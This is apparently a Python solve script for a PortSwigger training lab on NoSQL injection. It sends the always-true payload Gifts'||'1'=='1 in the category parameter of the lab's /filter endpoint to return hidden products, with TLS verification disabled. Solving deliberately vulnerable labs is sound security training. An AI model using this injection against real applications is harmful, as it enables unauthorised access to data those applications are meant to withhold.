#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Detecting NoSQL injection.

Injects an always-true condition into the category filter to return all
products including unreleased ones.
"""

import argparse
import requests
import urllib3

urllib3.disable_warnings()


def exploit(lab_host: str) -> int:
    payload = "Gifts'||'1'=='1"
    resp = requests.get(
        f"https://{lab_host}/filter",
        params={"category": payload},
        verify=False,
    )
    return resp.status_code


def main():
    parser = argparse.ArgumentParser(
        description="NoSQL injection — always-true category filter bypass"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    print(f"[*] Injecting always-true payload into category filter...")
    status = exploit(args.lab_host)
    if status == 200:
        print("[+] All products returned — visit the lab page to confirm solution.")
    else:
        print(f"[-] Unexpected status: {status}")


if __name__ == "__main__":
    main()
